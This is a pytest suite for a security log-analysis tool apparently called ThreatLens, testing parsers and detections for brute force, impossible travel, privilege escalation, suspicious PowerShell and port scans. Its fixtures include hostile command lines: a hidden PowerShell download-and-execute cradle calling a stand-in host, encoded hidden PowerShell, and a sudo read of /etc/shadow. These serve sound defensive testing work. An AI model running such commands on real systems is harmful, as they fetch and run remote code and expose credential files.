"""ThreatLens test suite.

Covers: parser correctness, each detection's trigger and non-trigger
behavior, and an end-to-end engine run against the bundled sample data.
"""

from __future__ import annotations

import json
from datetime import datetime, timedelta
from pathlib import Path

import pytest

from threatlens.detections.brute_force import BruteForceDetection
from threatlens.detections.impossible_travel import ImpossibleTravelDetection, GeoIP
from threatlens.detections.port_scan import PortScanDetection
from threatlens.detections.privilege_escalation import PrivilegeEscalationDetection
from threatlens.detections.suspicious_powershell import SuspiciousPowerShellDetection
from threatlens.engine import Engine
from threatlens.models import Event, Severity
from threatlens.parsers.base import get_parser

ROOT = Path(__file__).resolve().parents[1]
SAMPLES = ROOT / "data" / "samples"

T0 = datetime(2026, 7, 3, 12, 0, 0)


def ev(minutes=0, seconds=0, **kw):
    defaults = dict(timestamp=T0 + timedelta(minutes=minutes, seconds=seconds),
                    source="test", event_type="other")
    defaults.update(kw)
    return Event(**defaults)


# ---------------------------------------------------------------- parsers

class TestLinuxAuthParser:
    def test_failed_password(self):
        p = get_parser("linux_auth")
        e = p.parse_line("Jul  3 02:14:07 web-01 sshd[1043]: Failed password "
                         "for invalid user admin from 203.0.113.7 port 51122 ssh2")
        assert e.event_type == "auth_failure"
        assert e.user == "admin"
        assert e.src_ip == "203.0.113.7"
        assert e.host == "web-01"

    def test_accepted_publickey(self):
        p = get_parser("linux_auth")
        e = p.parse_line("Jul  3 09:05:00 bastion sshd[3001]: Accepted "
                         "publickey for a.reyes from 64.201.10.44 port 50412 ssh2")
        assert e.event_type == "auth_success"
        assert e.user == "a.reyes"

    def test_sudo_command(self):
        p = get_parser("linux_auth")
        e = p.parse_line("Jul  3 22:17:00 app-01 sudo:   deploy : TTY=pts/2 ; "
                         "PWD=/tmp ; USER=root ; COMMAND=/bin/bash")
        assert e.event_type == "sudo_command"
        assert e.command_line == "/bin/bash"
        assert e.fields["target_user"] == "root"

    def test_garbage_line_returns_none(self):
        assert get_parser("linux_auth").parse_line("not a log line") is None


class TestWindowsEventParser:
    def test_failed_logon(self):
        p = get_parser("windows_event")
        e = p.parse_line(json.dumps({
            "TimeCreated": "2026-07-03T02:14:07", "EventID": 4625,
            "Computer": "DC-01", "TargetUserName": "svc_backup",
            "IpAddress": "203.0.113.7"}))
        assert e.event_type == "auth_failure"
        assert e.fields["event_id"] == 4625

    def test_process_create(self):
        p = get_parser("windows_event")
        e = p.parse_line(json.dumps({
            "TimeCreated": "2026-07-03T03:24:00", "EventID": 4688,
            "Computer": "WS-14", "SubjectUserName": "deploy",
            "NewProcessName": "powershell.exe",
            "CommandLine": "powershell -enc AAAA"}))
        assert e.event_type == "process_create"
        assert "enc" in e.command_line

    def test_invalid_json_returns_none(self):
        assert get_parser("windows_event").parse_line("{broken json") is None


class TestFirewallParser:
    def test_block_line(self):
        p = get_parser("firewall")
        e = p.parse_line("Jul  3 01:33:00 fw-01 filterlog: "
                         "block,wan,tcp,192.0.2.55,10.0.4.10,3389")
        assert e.event_type == "fw_block"
        assert e.dst_port == 3389
        assert e.src_ip == "192.0.2.55"


# ------------------------------------------------------------- detections

class TestBruteForce:
    def _failures(self, n, ip="203.0.113.7", user="root"):
        return [ev(seconds=20 * i, event_type="auth_failure",
                   src_ip=ip, user=user, host="web-01") for i in range(n)]

    def test_triggers_at_threshold(self):
        det = BruteForceDetection({"threshold": 5, "window_minutes": 10})
        alerts = list(det.analyze(self._failures(5)))
        assert len(alerts) == 1
        assert alerts[0].severity == Severity.HIGH
        assert alerts[0].mitre_technique_id == "T1110"

    def test_below_threshold_silent(self):
        det = BruteForceDetection({"threshold": 5, "window_minutes": 10})
        assert list(det.analyze(self._failures(4))) == []

    def test_failures_outside_window_silent(self):
        det = BruteForceDetection({"threshold": 5, "window_minutes": 10})
        events = [ev(minutes=15 * i, event_type="auth_failure",
                     src_ip="203.0.113.7", user="root") for i in range(6)]
        assert list(det.analyze(events)) == []

    def test_success_after_brute_force_escalates_to_critical(self):
        det = BruteForceDetection({"threshold": 5, "window_minutes": 10})
        events = self._failures(6)
        events.append(ev(minutes=5, event_type="auth_success",
                         src_ip="203.0.113.7", user="deploy"))
        alerts = list(det.analyze(events))
        assert [a.severity for a in alerts] == [Severity.HIGH, Severity.CRITICAL]

    def test_spray_variant_labelled(self):
        det = BruteForceDetection({"threshold": 5, "window_minutes": 10,
                                   "spray_user_threshold": 5})
        events = [ev(seconds=30 * i, event_type="auth_failure",
                     src_ip="198.51.100.23", user=f"user{i}")
                  for i in range(6)]
        alerts = list(det.analyze(events))
        assert alerts[0].mitre_technique_id == "T1110.003"


class TestImpossibleTravel:
    def test_geoip_lookup(self):
        geo = GeoIP(ROOT / "data" / "geoip.csv")
        hit = geo.lookup("185.220.101.9")
        assert hit and hit["country"] == "UA"
        assert geo.lookup("8.8.8.8") is None  # not in table

    def test_impossible_hop_alerts(self):
        det = ImpossibleTravelDetection(
            {"geoip_path": str(ROOT / "data" / "geoip.csv")})
        events = [
            ev(minutes=0, event_type="auth_success", user="a.reyes",
               src_ip="64.201.10.44"),               # San Antonio
            ev(minutes=41, event_type="auth_success", user="a.reyes",
               src_ip="185.220.101.9"),              # Kyiv, 41 min later
        ]
        alerts = list(det.analyze(events))
        assert len(alerts) == 1
        assert alerts[0].context["implied_speed_kmh"] > 900

    def test_plausible_travel_silent(self):
        det = ImpossibleTravelDetection(
            {"geoip_path": str(ROOT / "data" / "geoip.csv")})
        events = [
            ev(minutes=0, event_type="auth_success", user="s.patel",
               src_ip="64.201.10.44"),               # San Antonio
            ev(minutes=300, event_type="auth_success", user="s.patel",
               src_ip="98.180.12.9"),                # Dallas, 5 hours later
        ]
        assert list(det.analyze(events)) == []


class TestPrivilegeEscalation:
    def test_backdoor_admin_is_critical(self):
        det = PrivilegeEscalationDetection({"backdoor_window_minutes": 30})
        events = [
            ev(minutes=0, event_type="account_created", user="svc_x",
               host="DC-01", fields={"subject_user": "deploy"}),
            ev(minutes=9, event_type="group_membership_added", user="svc_x",
               host="DC-01", fields={"group_name": "Domain Admins",
                                     "subject_user": "deploy"}),
        ]
        alerts = list(det.analyze(events))
        assert len(alerts) == 1
        assert alerts[0].severity == Severity.CRITICAL
        assert alerts[0].mitre_technique_id == "T1136.001"

    def test_group_add_without_creation_is_medium(self):
        det = PrivilegeEscalationDetection()
        events = [ev(event_type="group_membership_added", user="j.nguyen",
                     fields={"group_name": "Administrators",
                             "subject_user": "it_admin"})]
        alerts = list(det.analyze(events))
        assert alerts[0].severity == Severity.MEDIUM

    def test_nonprivileged_group_silent(self):
        det = PrivilegeEscalationDetection()
        events = [ev(event_type="group_membership_added", user="j.nguyen",
                     fields={"group_name": "Marketing"})]
        assert list(det.analyze(events)) == []

    def test_suspicious_sudo(self):
        det = PrivilegeEscalationDetection()
        events = [ev(event_type="sudo_command", user="deploy",
                     command_line="/usr/bin/cat /etc/shadow")]
        alerts = list(det.analyze(events))
        assert len(alerts) == 1
        assert alerts[0].mitre_technique_id == "T1548.003"

    def test_routine_sudo_silent(self):
        det = PrivilegeEscalationDetection()
        events = [ev(event_type="sudo_command", user="deploy",
                     command_line="/usr/bin/systemctl restart nginx")]
        assert list(det.analyze(events)) == []


class TestSuspiciousPowerShell:
    def _ps(self, cmdline):
        return ev(event_type="process_create", user="deploy", host="WS-14",
                  process=r"C:\...\powershell.exe", command_line=cmdline)

    def test_download_cradle_is_critical(self):
        det = SuspiciousPowerShellDetection()
        alerts = list(det.analyze([self._ps(
            'powershell.exe -nop -w hidden -c "IEX (New-Object '
            "Net.WebClient).DownloadString('http://x/s.ps1')\"")]))
        assert len(alerts) == 1
        assert alerts[0].severity == Severity.CRITICAL

    def test_encoded_hidden_alerts(self):
        det = SuspiciousPowerShellDetection()
        alerts = list(det.analyze([self._ps(
            "powershell.exe -NoP -W Hidden -Enc SQBFAFgA...")]))
        assert len(alerts) == 1

    def test_benign_admin_script_silent(self):
        det = SuspiciousPowerShellDetection()
        alerts = list(det.analyze([self._ps(
            "powershell.exe -NoProfile -File C:\\scripts\\backup.ps1")]))
        assert alerts == []

    def test_non_powershell_ignored(self):
        det = SuspiciousPowerShellDetection()
        e = ev(event_type="process_create", process=r"C:\...\notepad.exe",
               command_line="notepad.exe -enc whatever iex bypass hidden")
        assert list(det.analyze([e])) == []


class TestPortScan:
    def test_vertical_scan(self):
        det = PortScanDetection({"port_threshold": 15, "window_minutes": 5})
        events = [ev(seconds=9 * i, event_type="fw_block", src_ip="192.0.2.55",
                     dst_ip="10.0.4.10", dst_port=20 + i) for i in range(16)]
        alerts = list(det.analyze(events))
        assert any(a.rule_name == "Vertical Port Scan" for a in alerts)

    def test_horizontal_sweep(self):
        det = PortScanDetection({"host_threshold": 10, "window_minutes": 5})
        events = [ev(seconds=12 * i, event_type="fw_block", src_ip="192.0.2.55",
                     dst_ip=f"10.0.4.{20 + i}", dst_port=3389) for i in range(11)]
        alerts = list(det.analyze(events))
        assert any(a.rule_name == "Horizontal Port Sweep" for a in alerts)

    def test_scattered_blocks_silent(self):
        det = PortScanDetection()
        events = [ev(minutes=30 * i, event_type="fw_block", src_ip="198.51.100.9",
                     dst_ip="10.0.4.10", dst_port=445) for i in range(5)]
        assert list(det.analyze(events)) == []


# ------------------------------------------------------------ integration

@pytest.fixture(scope="module")
def run():
    engine = Engine()
    return engine.run({
        "linux_auth": [SAMPLES / "auth.log"],
        "windows_event": [SAMPLES / "windows_events.jsonl"],
        "firewall": [SAMPLES / "firewall.log"],
    })


class TestEndToEnd:

    def test_all_sources_parsed(self, run):
        _, stats = run
        assert stats.events_parsed > 600
        assert set(stats.events_by_source) == {"linux_auth", "windows_event",
                                               "firewall"}

    def test_planted_criticals_detected(self, run):
        alerts, _ = run
        names = {a.rule_name for a in alerts
                 if a.severity == Severity.CRITICAL}
        assert "Successful Login After Brute Force" in names        # A1
        assert "Backdoor Admin Account Created" in names            # A4
        assert "Suspicious PowerShell Execution" in names           # A5

    def test_all_five_rules_fire(self, run):
        alerts, _ = run
        assert {a.rule_id for a in alerts} == {"TL-001", "TL-002", "TL-003",
                                               "TL-004", "TL-005"}

    def test_alert_volume_is_triageable(self, run):
        alerts, _ = run
        # A tuned ruleset over ~650 events should not flood the queue.
        assert len(alerts) < 25

    def test_alerts_sorted_by_severity(self, run):
        alerts, _ = run
        ranks = [a.severity.rank for a in alerts]
        assert ranks == sorted(ranks, reverse=True)
